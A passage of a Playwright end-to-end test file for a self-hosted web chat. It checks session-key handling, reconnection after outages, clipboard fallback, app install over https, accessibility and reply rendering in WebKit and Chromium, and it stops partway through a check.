// The web chat end to end, in real browsers (WebKit as an iPhone, Chromium as a Pixel and at a
// desktop's 1280×800): the page, the real `wb chat serve`, and `wb chat` on the Claude side.
// Run: node tests/e2e_chat.mts (Node runs it as it is: its types are stripped, #1323)
// Needs Playwright: PLAYWRIGHT=/path/to/node_modules/playwright (it isn't a workbench dependency).
import { spawn, execFileSync } from 'node:child_process'
import type { ChildProcess } from 'node:child_process'
import { mkdtempSync, mkdirSync, writeFileSync, appendFileSync, copyFileSync, readFileSync, readdirSync, existsSync, rmSync, statSync, utimesSync, chmodSync } from 'node:fs'
import { createRequire } from 'node:module'
import { createServer, connect as dial } from 'node:net'
import type { Socket } from 'node:net'
import { runInNewContext } from 'node:vm'
import { tmpdir } from 'node:os'
import { deflateSync } from 'node:zlib'
import { join, dirname } from 'node:path'
import { fileURLToPath } from 'node:url'
import * as statsView from './e2e_stats.mts'
import * as settingsView from './e2e_settings.mts'
import * as studioView from './e2e_studio.mts'
import * as connectView from './e2e_connect.mts'
import * as tourView from './e2e_tour.mts'

const ROOT = join(dirname(fileURLToPath(import.meta.url)), '..')
// untyped: Playwright isn't a dependency, and its types come with it
const pw: any = createRequire(import.meta.url)(process.env.PLAYWRIGHT || 'playwright')
const home = mkdtempSync(join(tmpdir(), 'wbchat-'))
// The user's roles, OpenCode config and OpenCode stay out too (#1286): the Settings rows run `wb
// route --json` and `wb models --json`, and the user's catalog, read in the background into this
// WB_HOME's hosted.json, renamed the Stats check's providers on the next engine. Their image and
// video engines too (#1720, 2026-12-03): one in the user's images.json is `wb models --json`'s
// `media`, which gives each role a generator row under More, and the #1553 check failed on any
// machine that has one, though CI's has none
const env = { ...process.env, WB_HOME: join(home, 'state'), WB_CHAT_TOKEN: join(home, 'token'),
  WB_CHAT_CONFIG: join(home, 'chat.json'), WB_SAVINGS: join(home, 'savings.json'), WB_AUDIO: join(home, 'audio.json'),
  WB_IMAGES: join(home, 'images.json'), WB_VIDEOS: join(home, 'videos.json'),
  WB_SERVICES: join(home, 'services.json'),  // the online services' models are engines too (2026-12-04): never the user's
  WB_ROUTES: join(home, 'routes.json'), WB_OPENCODE_CONFIG: join(home, 'opencode.json'), WB_OPENCODE_BIN: 'false',
  // a GPU listener's turn (#1203): the lease here, never a shared GPU's, and no model of the
  // user's unloaded for it (WB_FAKE_MODELS: free_gpu does nothing; no config of theirs read)
  WB_GPU_DIR: join(home, 'state'), WB_FAKE_MODELS: '1',
  WB_MODELS: join(home, 'wb-models.json'), WB_STUDIO: join(home, 'studio'),  // not the user's
  // nor their hidden list nor their door cards (Settings' Hidden from agents and Sandboxes, 2026-12-07)
  WB_COMMANDS: join(home, 'commands.json'), WB_ROLES: join(home, 'roles') }
// Two catalogs of the user's own beside chat.json (chat.i18n_dirs; docs/translations.md), a few
// strings each, written only for the one check that serves them (finish()'s): none ships, so every
// other check sees the page as it ships, in English with no Language row
const I18N_DE = { 'Send': 'Senden', 'Settings': 'Einstellungen', 'Message {who}': 'Nachricht an {who}',
  'History': 'Verlauf',
  'Language': 'Sprache', 'Web app': 'Web-App', 'Something new in the chat.': 'Etwas Neues im Chat.' }
const I18N_AR = { 'Send': 'إرسال', 'Settings': 'الإعدادات', 'Message {who}': 'رسالة إلى {who}',
  'History': 'السجل', 'Language': 'اللغة', 'Web app': 'تطبيق الويب' }
// a system Chromium when there is one (CHROMIUM names another), else Playwright's own
const CHROMIUM = process.env.CHROMIUM || (existsSync('/usr/bin/chromium') ? '/usr/bin/chromium' : '')
const PORT = Number(process.env.WB_E2E_PORT || 13371)
const wb = (...args: string[]) => execFileSync(join(ROOT, 'bin', 'wb'), args, { env, encoding: 'utf8' })
const sleep = (ms: number) => new Promise(r => setTimeout(r, ms))
// a phone is one of Playwright's devices; the desktop, Chromium at 1280×800 (#1284)
const DESKTOP = 'Desktop 1280×800'
const devices: Record<string, object> = { [DESKTOP]: { viewport: { width: 1280, height: 800 } } }
const ctxFor = (device?: string) => device ? (devices[device] || pw.devices[device]) : {}

let server!: ChildProcess  // started by run() before any use
function startServer(more: Record<string, string> = {}) {  // more: New chat's fake claude first on PATH (#1713)
  server = spawn(join(ROOT, 'bin', 'wb'), ['chat', 'serve', '--port', String(PORT)],
    { env: { ...env, ...more }, stdio: 'ignore' })
}
async function stopServer() {
  server.kill('SIGTERM')
  await new Promise(r => server.once('exit', r))
}
const messages = () => existsSync(join(home, 'state/chat/messages.jsonl'))
  ? readFileSync(join(home, 'state/chat/messages.jsonl'), 'utf8').trim().split('\n').filter(Boolean).map(l => JSON.parse(l)) : []
// a whole RGBA PNG of w×h whose every pixel is `rgba` (four bytes): what `wb chat listen` sends as an image
const CRC = Array.from({ length: 256 }, (_, n) => { let c = n; for (let k = 0; k < 8; k++) c = c & 1 ? 0xedb88320 ^ (c >>> 1) : c >>> 1; return c >>> 0 })
const crc32 = (b: Buffer) => { let c = 0xffffffff; for (const x of b) c = CRC[(c ^ x) & 0xff] ^ (c >>> 8); return (c ^ 0xffffffff) >>> 0 }
function png(w: number, h: number, rgba: number[]) {
  const chunk = (type: string, body: Buffer) => {
    const head = Buffer.alloc(8); head.writeUInt32BE(body.length, 0); head.write(type, 4)
    const crc = Buffer.alloc(4); crc.writeUInt32BE(crc32(Buffer.concat([head.subarray(4), body])), 0)
    return Buffer.concat([head, body, crc])
  }
  const ihdr = Buffer.alloc(13); ihdr.writeUInt32BE(w, 0); ihdr.writeUInt32BE(h, 4); ihdr.set([8, 6, 0, 0, 0], 8)
  const row = Buffer.concat([Buffer.from([0]), Buffer.from(Array.from({ length: w }, () => rgba).flat())])
  return Buffer.concat([Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]), chunk('IHDR', ihdr),
    chunk('IDAT', deflateSync(Buffer.concat(Array.from({ length: h }, () => row)))), chunk('IEND', Buffer.alloc(0))])
}
const listen = (busy: boolean) => writeFileSync(join(home, 'state/chat/listener.json'),
  JSON.stringify({ session: 's1', cwd: '/home/u/project', pid: process.pid, busy }))

let failed = 0
async function check(name: string, fn: () => Promise<unknown>) {
  try { await fn(); console.log('ok   ' + name) }
  catch (e) { failed++; console.log('FAIL ' + name + '\n     ' + String((e as Error).message || e).split('\n')[0]) }
}
// Every wait is on its condition, never a fixed sleep, and generous: CI's runners are slow at
// random, and a different check failed each run (#1223). A sleep below is a claim that something
// does not happen, or a span the page's own clock must pass.
const until = async (fn: () => unknown, ms = 20000) => {
  const end = Date.now() + ms
  for (;;) {
    try { if (await fn()) return } catch {}
    if (Date.now() > end) throw new Error('timed out: ' + fn.toString().slice(0, 120))
    await sleep(100)
  }
}

async function run(engine: string, device?: string) {
  console.log(`\n== ${engine}${device ? ' as ' + device : ''}`)
  const desktop = device === DESKTOP
  wb('chat', 'log')  // makes the chat directory
  wb('chat', 'url')  // and the key
  writeFileSync(join(home, 'state/chat/messages.jsonl'), '')
  writeFileSync(join(home, 'state/chat/receipts.jsonl'), '')
  writeFileSync(join(home, 'state/chat/listener.json'), '{}')
  rmSync(join(home, 'state/chat/open.json'), { force: true })  // the last engine's unread, rebuilt from the files
  rmSync(join(home, 'state/chat/threads.jsonl'), { force: true })  // and its conversations (#1703)
  writeFileSync(join(home, 'state/results.jsonl'), '')
  const token = readFileSync(env.WB_CHAT_TOKEN, 'utf8').trim()
  startServer()
  const base = `http://localhost:${PORT}/`
  await until(async () => (await fetch(base)).status > 0)  // listening: 800 ms was a guess (#1223)
  const browser = await pw[engine].launch(engine === 'chromium' && CHROMIUM ? { executablePath: CHROMIUM } : {})
  // Every page here opens as a device that has seen the tour (tour.ts, 2026-12-02): on a first load
  // it covers the page, and the checks below would click into it. e2e_tour.mts opens its own, untoured
  const untouredContext = browser.newContext.bind(browser)
  browser.newContext = async (opts?: object) => {
    const c = await untouredContext(opts)
    await c.addInitScript(() => { try { localStorage.setItem('wb-tour-seen', 'true') } catch {} })
    return c
  }
  const ctx = await browser.newContext(ctxFor(device))
  const page = await ctx.newPage()
  // the server's thread held back 1.5 s while this tab's sessionStorage says `e2e-hold`, by the
  // page's own fetch: Playwright's routes saw these requests but no longer held them once the
  // service worker was registered, in Chromium as in WebKit (#1223). And `e2e-lose` (a path): its
  // next POST reaches the server, whose whole answer the page then never hears, once. A route
  // did that for New chat's check (#1796), and in WebKit, the page under its service worker, never
  // saw the POST: the start was answered, and the check waited on "didn't answer" (2026-12-04).
  // And the page's /api/active posts counted, made and still in flight, for the #959 check to start
  // from none in flight and judge by its own count, never by page.json's time after a sleep
  await page.addInitScript(() => {
    const real = window.fetch
    window._activePosts = 0; window._activeOpen = 0
    window.fetch = (u, o) => {
      if (/\/api\/active$/.test(String(u))) {
        window._activePosts++; window._activeOpen++
        return real(u, o).finally(() => { window._activeOpen-- })
      }
      let hold = false, lose = false
      try {
        hold = !!sessionStorage.getItem('e2e-hold') && /\/api\/(state|stream)(\?|$)/.test(String(u))  // its profiles=1 (sandbox phase 4)
        lose = o?.method === 'POST' && sessionStorage.getItem('e2e-lose') === String(u)
        if (lose) sessionStorage.removeItem('e2e-lose')
      } catch {}
      if (lose) return real(u, o).then(r => r.text()).then(() => { throw new TypeError('the answer lost') })
      return hold ? new Promise(r => setTimeout(r, 1500)).then(() => real(u, o)) : real(u, o)
    }
  })
  const errors: string[] = []
  // WebKit reports a same-origin fetch that a reload cut off as "Fetch API cannot load … due to
  // access control checks", a console message Playwright hands over as a page error (a pair's
  // images asked for as the page unloaded, #1223). Every fetch here is same-origin, so no access
  // control applies: that wording is only the cut-off load, never the page's script
  const onError = (e: unknown) => { if (!/^(\w*Error: )?Fetch API cannot load .+ due to access control checks\.?$/.test(String(e))) errors.push(String(e)) }
  page.on('pageerror', onError)

  await check('opens with the key, keeps it, drops it from the address', async () => {
    await page.goto(base + '#token=' + token)
    await until(async () => (await page.textContent('#presence-text')).includes('No session is listening'))
    if (page.url().includes('token')) throw new Error('token still in the URL: ' + page.url())
    // #1339: no driver known yet, so the box and the story name both, never "your driver"
    await until(async () => (await page.getAttribute('#input', 'placeholder')) === 'Message Claude or OpenCode'
      && (await page.textContent('#intro p')).includes('Message Claude or OpenCode from anywhere'))
  })
  // #1707: the link's token only until its first answer, then the session's cookie and its proof
  const stored = (p: any) => p.evaluate(() => Object.fromEntries(Object.keys(localStorage).map(k => [k, localStorage.getItem(k)])))
  await check('keeps the session\'s proof, never the token, and a reload goes on without the link (#1707)', async () => {
    await until(async () => ((await stored(page))['wb-chat-proof'] || '').length > 20)
    const kept = await stored(page)
    if ('wb-chat-token' in kept || Object.values(kept).some(v => String(v).includes(token))) throw new Error('the token is stored: ' + Object.keys(kept))
    const sent: Record<string, string>[] = []
    const seen = (r: any) => { if (r.url().includes('/api/')) sent.push(r.headers()) }
    page.on('request', seen)
    try {
      await page.reload()
      await until(async () => (await page.textContent('#presence-text')).includes('No session is listening'))
      await until(() => sent.length >= 2)
    } finally { page.off('request', seen) }
    const proof = JSON.parse(kept['wb-chat-proof']!)
    if (sent.some(h => h['authorization'] || h['x-wb-session'] !== proof)) throw new Error('sent: ' + JSON.stringify(sent.map(h => Object.keys(h))))
  })
  await check('an older page\'s stored token is taken to a session once and dropped; a session ended asks for the link again, saying so (#1707)', async () => {
    const c = await browser.newContext({ ...ctxFor(device), serviceWorkers: 'block' })
    await c.addInitScript((t: string) => { try { if (!sessionStorage.getItem('e2e-once')) { localStorage.setItem('wb-chat-token', JSON.stringify(t)); sessionStorage.setItem('e2e-once', '1') } } catch {} }, token)
    const p = await c.newPage()
    try {
      await p.goto(base)
      await until(async () => { const k = await stored(p); return !('wb-chat-token' in k) && (k['wb-chat-proof'] || '').length > 20 })
      await until(async () => (await p.textContent('#presence-text')).includes('No session is listening'))
      await c.clearCookies()                                   // the cookie gone, as a new key on the computer ends it
      await p.reload()
      await until(() => p.evaluate(() => !!document.querySelector('.keyless')))
      const said = await p.textContent('.keyless p')
      if (!said.includes("This page's session ended") || !said.includes('wb server url')) throw new Error(said)
      await p.fill('.keyless input', base + '#token=' + token)  // the link again: a new session
      await p.locator('.keyless input').blur()
      await until(async () => (await p.textContent('#presence-text')).includes('No session is listening'))
      if ('wb-chat-token' in await stored(p)) throw new Error('the pasted token was stored')
    } finally { await c.close() }
  })
  await check('shows a listening session at once', async () => {
    listen(false)
    await until(async () => (await page.textContent('#presence-text')).includes('is listening in ~/project'))
    await until(async () => (await page.getAttribute('#input', 'placeholder')) === 'Message Claude')  // the listener's (#1339)
  })
  // #1341: the chat says what it is for, in the empty state, and over a thread as a hint until
  // dismissed, naming the driver that listens (#1355: the story's `purpose`, story.ts)
  const PURPOSE = 'Message Claude from anywhere: most work can run from here.'
  await check('the empty state says what the chat is for, and no hint repeats it', async () => {
    if (!(await page.textContent('#intro p')).replace(/\s+/g, ' ').includes(PURPOSE)) throw new Error(await page.textContent('#intro p'))
    if (await page.locator('#hint').isVisible()) throw new Error('the hint shows over the empty state')
    // #1339: the starter chips, the first tap on the simple path, are 44 px to tap
    const chips = await page.$$eval('#intro .chip', (x: Element[]) => x.map(c => Math.round(c.getBoundingClientRect().height)))
    if (!chips.length || chips.some((h: number) => h < 44)) throw new Error('the chips: ' + chips)
  })
  await check('a starter chip tapped after typing puts its words after the typed ones, and the draft keeps both', async () => {
    // #1779: the chip set the box to its words, the typed message and its saved draft gone
    const saved = () => page.evaluate(() => localStorage.getItem('wb-chat-draft'))
    await page.fill('#input', 'a long message half typed')
    await page.click('#intro .chip:has-text("Status?")')
    const both = 'a long message half typed\n\nStatus?'
    await until(async () => (await page.inputValue('#input')) === both)
    await page.click('#intro .chip:has-text("Status?")')  // a second tap adds nothing
    if ((await page.inputValue('#input')) !== both) throw new Error('the box holds ' + JSON.stringify(await page.inputValue('#input')))
    if (await saved() !== JSON.stringify(both)) throw new Error('the saved draft: ' + await saved())
    await page.fill('#input', '')
    await page.click('#intro .chip:has-text("What needs me?")')  // an empty box: the chip's words, saved too
    await until(async () => (await page.inputValue('#input')) === 'What needs me?' && await saved() === JSON.stringify('What needs me?'))
    await page.fill('#input', '')
  })
  await check('a sent message lands once, with its tick', async () => {
    await page.fill('#input', 'hello from the phone')
    await page.click('#send')
    await until(() => messages().length === 1)
    await until(async () => (await page.locator('.row.user .meta').last().textContent()).includes('Delivered'))
    if (await page.inputValue('#input')) throw new Error('the box was not cleared')
    // #1339: a row says whose it is and when; its tick is drawn, not read out
    const named = await page.evaluate(() => { const r = [...document.querySelectorAll('.row.user')].at(-1)!
      return { role: r.getAttribute('role'), label: r.getAttribute('aria-label'), tick: r.querySelector('.tick')!.getAttribute('aria-hidden') } })
    if (named.role !== 'group' || !/^You, \d/.test(named.label || '') || named.tick !== 'true') throw new Error(JSON.stringify(named))
    // #1339: what the chat is for is known once a message is sent: the hint goes, for good
    if (await page.locator('#hint').isVisible() || await page.evaluate(() => localStorage.getItem('wb-chat-hint')) !== 'true')
      throw new Error('the hint stayed after the first message sent')
  })
  await check('over a thread the hint shows once, hides while the state line says the same, dismisses, and stays dismissed after a reload', async () => {
    await page.evaluate(() => localStorage.removeItem('wb-chat-hint'))  // this device never sent: as another one's thread
    await page.reload()
    await until(async () => await page.locator('#hint').isVisible())
    // no session listening: the state line says how to start one, and the hint, the same, hides (#1339)
    writeFileSync(join(home, 'state/chat/listener.json'), '{}')
    await until(async () => (await page.locator('#driver-state').isVisible()) && await page.locator('#hint').isHidden())
    listen(false)
    await until(async () => (await page.locator('#driver-state').isHidden()) && await page.locator('#hint').isVisible())
    const said = (await page.textContent('#hint-text')).replace(/\s+/g, ' ')
    for (const want of [PURPOSE, 'waits in its terminal', 'permissions granted'])
      if (!said.includes(want)) throw new Error(said)
    const x = await page.evaluate(() => document.getElementById('hint-x')!.getBoundingClientRect().toJSON())
    if (x.width < 44 || x.height < 44) throw new Error('the hint\'s ✕: ' + JSON.stringify(x))  // #1339
    await page.click('#hint-x')
    await until(async () => await page.locator('#hint').isHidden())
    if (await page.evaluate(() => localStorage.getItem('wb-chat-hint')) !== 'true') throw new Error('the dismissal was not kept')
    await page.reload()
    await until(async () => (await page.locator('.row').count()) >= 1)
    await sleep(500)  // a claim that it does not come back
    if (await page.locator('#hint').isVisible()) throw new Error('the hint came back after a reload')
  })
  await check('where storage throws, the hint still shows and dismisses, and the page still works', async () => {
    const p = await ctx.newPage()
    const errs: string[] = []
    p.on('pageerror', (e: unknown) => errs.push(String(e)))
    await p.addInitScript(() => {
      for (const f of ['getItem', 'setItem', 'removeItem', 'key']) Storage.prototype[f] = () => { throw new DOMException('denied', 'SecurityError') }
    })
    try {
      await p.goto(base + '#token=' + token)
      // with no storage the tour can't know it was seen: it shows on each load, and Esc ends it (tour.ts)
      await until(() => p.evaluate(() => !document.getElementById('tour')!.hidden))
      await p.keyboard.press('Escape')
      await until(() => p.evaluate(() => document.getElementById('tour')!.hidden))
      await until(async () => (await p.locator('.row').count()) >= 1)
      await until(async () => await p.locator('#hint').isVisible())
      await p.click('#hint-x')
      await until(async () => await p.locator('#hint').isHidden())
      if (errs.length) throw new Error(errs.join(' | '))
    } finally { await p.close() }
  })
  await check('a receipt shows as read', async () => {
    wb('chat', 'ack', messages()[0].id, '--by', 's1')
    await until(async () => (await page.locator('.row.user .meta').last().textContent()).includes('Read by Claude'))
  })
  await check('working shows while the turn runs, then Claude\'s reply is revealed in full', async () => {
    listen(true)
    await until(async () => (await page.locator('.thread .working').count()) === 1)
    wb('chat', 'reply', '--text', 'On it.\n\n- **step 2** in review\n- `make test` passes')
    listen(false)
    await until(async () => (await page.locator('.row.claude .bubble').last().textContent()).includes('make test passes'))
    await until(async () => (await page.locator('.row.claude .bubble strong').count()) === 1)
    if (await page.locator('.thread .working').count()) throw new Error('still shows working')
    const named = await page.evaluate(() => { const r = [...document.querySelectorAll('.row.claude')].at(-1)!
      return { label: r.getAttribute('aria-label'), copy: r.querySelector('.meta button')!.getAttribute('aria-label') } })
    if (!/^The driver, \d/.test(named.label || '')  // no driver wrote it (env has none): unnamed, 2026-12-02
         || named.copy !== 'Copy this reply') throw new Error(JSON.stringify(named))  // #1339
  })
  await check("Claude's reply copies over plain http at a LAN address, where navigator.clipboard is missing", async () => {
    // #745 (the 2026-11-21 audit, finding 104): navigator.clipboard exists only in a secure
    // context, so over http://100.x.y.z:<port> every tap said "copy failed"
    const p = await ctx.newPage()
    await p.addInitScript(() => {
      Object.defineProperty(Navigator.prototype, 'clipboard', { get: () => undefined, configurable: true })
      Object.defineProperty(window, 'isSecureContext', { get: () => false, configurable: true })
      const real = document.execCommand.bind(document)
      window.copied = []
      document.execCommand = (cmd, ...rest) => {
        const el = document.activeElement
        if (cmd === 'copy') window.copied.push(el && (el as HTMLInputElement).value !== undefined ? (el as HTMLInputElement).value.slice((el as HTMLInputElement).selectionStart!, (el as HTMLInputElement).selectionEnd!) : String(getSelection()))
        return real(cmd, ...rest)
      }
      // what the button said, once it changed: a state event redraws the row (and the button) at
      // once. Read 50 ms after the tap, a slow runner's copy had not answered yet (#1223)
      window.said = []
      addEventListener('click', e => {
        const t = e.target as HTMLElement, was = t.textContent
        if (t.tagName !== 'BUTTON') return
        const seen = new MutationObserver(() => { if (t.textContent !== was) { seen.disconnect(); window.said.push(t.textContent) } })
        seen.observe(t, { childList: true, characterData: true, subtree: true })
      }, true)
    })
    try {
      await p.goto(base)
      const row = p.locator('.row.claude').last()
      await until(async () => (await row.locator('.bubble').textContent()).includes('make test passes'))
      const button = row.locator('.meta button', { hasText: 'Copy' })
      await button.click()
      await until(async () => (await p.evaluate(() => window.said)).length === 1)
      const said = await p.evaluate(() => window.said)
      if (said[0] !== 'Copied') throw new Error('the button said ' + said[0])
      const got = await p.evaluate(() => window.copied)
      if (got.length !== 1 || !got[0].includes('`make test` passes')) throw new Error('copied ' + JSON.stringify(got))
      // the copy's own, put on the body: Studio's How you work boxes are textareas too (2026-12-02)
      if (await p.locator('body > textarea').count()) throw new Error('the copy textarea was left behind')
    } finally { await p.close() }
  })
  await check('a message sent while the server is down lands exactly once when it is back', async () => {
    await stopServer()
    await page.fill('#input', 'sent while you were down')
    await page.click('#send')
    await until(async () => (await page.locator('.row.user.pending').count()) === 1)
    await sleep(1500)
    startServer()
    await until(() => messages().filter(m => m.text === 'sent while you were down').length === 1, 20000)
    await until(async () => (await page.locator('.row.user.pending').count()) === 0, 20000)
    await sleep(1500)
    const n = messages().filter(m => m.text === 'sent while you were down').length
    if (n !== 1) throw new Error(`landed ${n} times`)
  })
  await check('the stream comes back after the outage: a new reply arrives', async () => {
    wb('chat', 'reply', '--text', 'Back again.')
    await until(async () => (await page.locator('.row.claude .bubble').last().textContent()).includes('Back again.'), 20000)
    await until(async () => await page.locator('#net').isHidden())
  })
  await check('while the computer can\'t be reached the header says so, never listening, and says listening again once it is back (#1415)', async () => {
    // #1415 (2026-11-25): the banner said "Can't reach the computer", the header under it "Claude ·
    // listening in …" with its green dot, the whole time
    const said = () => page.evaluate(() => ({ text: document.getElementById('presence-text')!.textContent, cls: document.getElementById('presence')!.className }))
    await stopServer()
    try {
      await until(async () => { const s = await said(); return s.text === "Can't reach the computer: messages wait" && !/listening|working/.test(s.cls) })
        .catch(async () => { throw new Error(JSON.stringify(await said())) })
    } finally { startServer() }
    await until(async () => (await said()).text.includes('is listening in ~/project'), 40000)
    await until(async () => await page.locator('#net').isHidden())
  })
  await check('a reload shows the same thread, nothing doubled, still keyed', async () => {
    await page.reload()
    await until(async () => (await page.locator('.row').count()) === 4)
    const texts = await page.locator('.row .bubble').allTextContents()
    if (new Set(texts).size !== texts.length) throw new Error('duplicates: ' + texts.join(' | '))
  })
  await check('the app installs only over https: no manifest over localhost, a keyed one over https, from a later visit too (#1707)', async () => {
    // a localhost install beside the tailnet's left two apps of one name (2026-11-18)
    if (await page.locator('link[rel=manifest]').count()) throw new Error('a manifest over http://localhost')
    // an https origin, served by the real server; each context's own cookie jar kept here, as an
    // iPhone app's cookies are its own, not Safari's (the user, 2026-11-18: no key to paste in the app)
    const https = async () => {
      const c: any = await browser.newContext({ ...ctxFor(device), serviceWorkers: 'block' })
      let jar = ''
      // the app's cookie gone, as 400 days unused end it: route.fetch sends the context's own too
      c.endSession = async () => { jar = ''; await c.clearCookies() }
      c.inSession = () => !!jar
      await c.route('https://chat.test/**', async (r: any) => {
        const url = r.request().url().replace('https://chat.test/', base)
        const headers = { ...r.request().headers(), 'sec-fetch-site': 'same-origin' }
        delete headers.cookie
        if (jar && url.includes('/api/')) headers.cookie = jar
        // the stream never ends, so route.fetch times out on it (30 s): a check that runs longer
        // threw it unhandled and ended the run; it is dropped, and the page dials again
        try {
          const a = await r.fetch({ url, headers })
          const set = a.headers()['set-cookie']
          if (set) jar = set.split(';')[0]
          await r.fulfill({ response: a })
        } catch { await r.abort().catch(() => {}) }
      })
      return c
    }
    const installKey = async (p: any) => {
      let href = ''
      await until(async () => /\?k=wbi-/.test(href = (await p.getAttribute('link[rel=manifest]', 'href')) || ''))
      if (href.includes(token)) throw new Error('the token in the manifest link: ' + href)
      const m = await p.evaluate(async (h: string) => (await fetch(h)).json(), href)
      if (m.start_url !== '/?install=' + decodeURIComponent(href.split('?k=')[1])) throw new Error('start_url ' + m.start_url)
      return m.start_url as string
    }
    const safari = await https()
    const p = await safari.newPage()
    await p.goto('https://chat.test/#token=' + token)
    await installKey(p)
    // #1707's review (2026-12-04): the next day's visit is keyed by its session alone (the token
    // dropped after the first answer), and its install was keyless, asking for the link in the app
    await p.goto('https://chat.test/')
    const start = await installKey(p)
    if (await p.locator('.keyless').count()) throw new Error('the later visit asked for the key')
    // the installed app: storage and cookies of its own, opened at its start_url, keyed
    const home = await https()
    const app = await home.newPage()
    await app.goto('https://chat.test' + start)
    await until(async () => (await app.locator('#presence-text').textContent() || '').includes('listening'), 40000)
    if (await app.locator('.keyless').count()) throw new Error('the installed app asked for the key')
    if (app.url().includes('install=')) throw new Error('the key left in the address bar: ' + app.url())
    // #1707's second review (2026-12-04): its session ended (a holiday away), the app's next
    // launch sent its stale proof alone and asked for the link inside the app; its start_url's
    // install key opens a new session
    await home.endSession()
    await app.goto('https://chat.test' + start)
    await until(() => home.inSession() || app.locator('.keyless').count(), 40000)  // a new session, or the link asked for
    if (!home.inSession() || await app.locator('.keyless').count()) throw new Error('the installed app asked for the key once its session ended')
    for (const c of [safari, home]) { await c.unrouteAll({ behavior: 'ignoreErrors' }); await c.close() }
  })
  await check('over plain http to a proxy name, the page gets its session from a GET, so a reload before any POST stays keyed (#1707)', async () => {
    // #1707's second review (2026-12-04): a browser sends no Sec-Fetch-Site to an http origin
    // that isn't localhost, and no Origin on a same-origin GET, so only a POST set the session;
    // a tab opened onto Settings, or in the background, never sent one, and a reload asked for
    // the link. POSTs are refused here, as that tab never sent one; and a reload before any
    // answer at all (the computer away) keeps the token, in that tab's sessionStorage only. The
    // stream never ends, which route.fetch can't pass on: refused here, the page's /api/state keys it
    const c = await browser.newContext({ ...ctxFor(device), serviceWorkers: 'block' })
    let jar = '', navs = 0, states: number[] = []
    await c.route('http://box.test/**', async (r: any) => {
      const url = r.request().url()
      if (r.request().isNavigationRequest()) navs++
      const away = navs < 2  // the first load's: none answered; the reload's on
      if (r.request().method() !== 'GET' || url.includes('/api/stream') || away && url.includes('/api/')) return r.abort().catch(() => {})
      const headers = { ...r.request().headers() }
      for (const h of ['sec-fetch-site', 'sec-fetch-mode', 'sec-fetch-dest', 'origin', 'cookie']) delete headers[h]
      if (jar) headers.cookie = jar
      try {
        const a = await r.fetch({ url: url.replace('http://box.test/', base), headers })
        const set = a.headers()['set-cookie']
        if (set) jar = set.split(';')[0]
        if (url.includes('/api/state')) states.push(a.status())
        await r.fulfill({ response: a })
      } catch { await r.abort().catch(() => {}) }
    })
    try {
      const p = await c.newPage()
      await p.goto('http://box.test/#token=' + token)
      await p.waitForTimeout(1000)
      if (Object.values(await stored(p)).some(v => String(v).includes(token))) throw new Error('the token in localStorage')
      await p.reload()
      await until(async () => ((await stored(p))['wb-chat-proof'] || '').length > 20, 40000)
      if (await p.evaluate(() => sessionStorage.getItem('wb-chat-held'))) throw new Error('the token held past its answer')
      if (!jar) throw new Error('no session cookie from a GET')
      await p.goto('http://box.test/#settings')
      states = []
      await p.reload()
      await until(() => states.includes(200), 40000)                 // keyed by its session alone
      if (states.includes(401) || await p.locator('.keyless').count()) throw new Error('the reload asked for the key: ' + states)
    } finally { await c.unrouteAll({ behavior: 'ignoreErrors' }); await c.close() }
  })
  // Playwright's WebKit doesn't route a page's requests once a service worker is registered
  if (engine === 'chromium') await check('a reload whose state is slow to come shows the last thread, connecting', async () => {
    await ctx.route('**/api/**', (r: any) => r.abort())
    await page.reload()
    await until(async () => (await page.locator('.row').count()) === 4)
    if (!(await page.textContent('#presence-text')).includes('Connecting')) throw new Error(await page.textContent('#presence-text'))
    await ctx.unroute('**/api/**')
    await until(async () => (await page.textContent('#presence-text')).includes('listening'), 40000)
  })
  await check('an update that changes no row re-adds none of their lines, and a new reply is said once, whole, outside the thread (#1408)', async () => {
    // #1408 (2026-11-25): the thread was the live region, and each update re-added every row's
    // time and `copy`, and a reply's reveal each growing fragment, for a screen reader to read out
    await page.evaluate(() => {
      window._metas = []
      new MutationObserver(ms => { for (const m of ms) for (const n of m.addedNodes) if (n.nodeType === 1 && (n as Element).closest('.meta')) window._metas.push(n.textContent) })
        .observe(document.getElementById('thread')!, { childList: true, subtree: true })
    })
    if (await page.evaluate(() => !!document.getElementById('thread')!.closest('[aria-live]'))) throw new Error('the thread is in a live region')
    listen(true)                                           // the presence alone changes
    await until(async () => (await page.textContent('#presence-text')).includes('working in'))
    listen(false)
    await until(async () => (await page.textContent('#presence-text')).includes('listening in'))
    const metas = await page.evaluate(() => window._metas)
    if (metas.length) throw new Error('lines made again: ' + JSON.stringify(metas))
    wb('chat', 'reply', '--text', 'Said once.\n\n- **whole** at the end')
    await until(async () => (await page.locator('.row.claude .bubble strong').last().textContent()) === 'whole')
    const said = await page.evaluate(() => [...document.querySelectorAll('#say p')].map(p => p.textContent).filter(t => t.includes('Said')))
    if (JSON.stringify(said) !== JSON.stringify(['Said once.\n\n- whole at the end'])) throw new Error(JSON.stringify(said))
  })
  await check("a message's copy button keeps the focus through an update (#1409)", async () => {
    // #1409 (2026-11-25): each update made every row's line anew, and the focus on its button fell to the page
    await page.locator('.row.claude').last().locator('.meta button').focus()
    const on = () => page.evaluate(() => { const a = document.activeElement; return !!(a && a.textContent === 'Copy' && a.closest('.row.claude')) })
    if (!(await on())) throw new Error('not focused to begin with')
    listen(true)
    await until(async () => (await page.textContent('#presence-text')).includes('working in'))
    listen(false)
    await until(async () => (await page.textContent('#presence-text')).includes('listening in'))
    if (!(await on())) throw new Error('the focus went to ' + await page.evaluate(() => document.activeElement && document.activeElement.tagName))
    await page.evaluate(() => (document.activeElement as HTMLElement).blur())
  })
  await check('the message box, focused, shows a ring at 3:1 or more against the page (#1411)', async () => {
    // #1411 (2026-11-25): outline none, and the border's tint alone, 1.6:1 against the unfocused one
    await page.focus('#input')
    const got = await page.locator('#input').evaluate(settingsView.ringContrast, true)
    await page.evaluate(() => document.getElementById('input')!.blur())
    if (!got.visible || got.ratio < 3) throw new Error(JSON.stringify(got))
  })
  await check("a reply's lead-in line, its bullets with no blank line between and a line after them show as a paragraph, a list and a paragraph (#1416)", async () => {
    // #1416 (2026-11-25): a block was a list only when every line was a bullet, so Claude's usual
    // lead-in and bullets showed as one paragraph of '- ' lines
    wb('chat', 'reply', '--text', 'Two tasks done, one failed:\n- **config-loader** waits\n- **parser-fix** failed\nBoth wait for you.')
    const bubble = page.locator('.row.claude .bubble').last()
    await until(async () => (await bubble.textContent()).includes('Both wait for you.') && !(await bubble.getAttribute('class')).includes('flowing'))
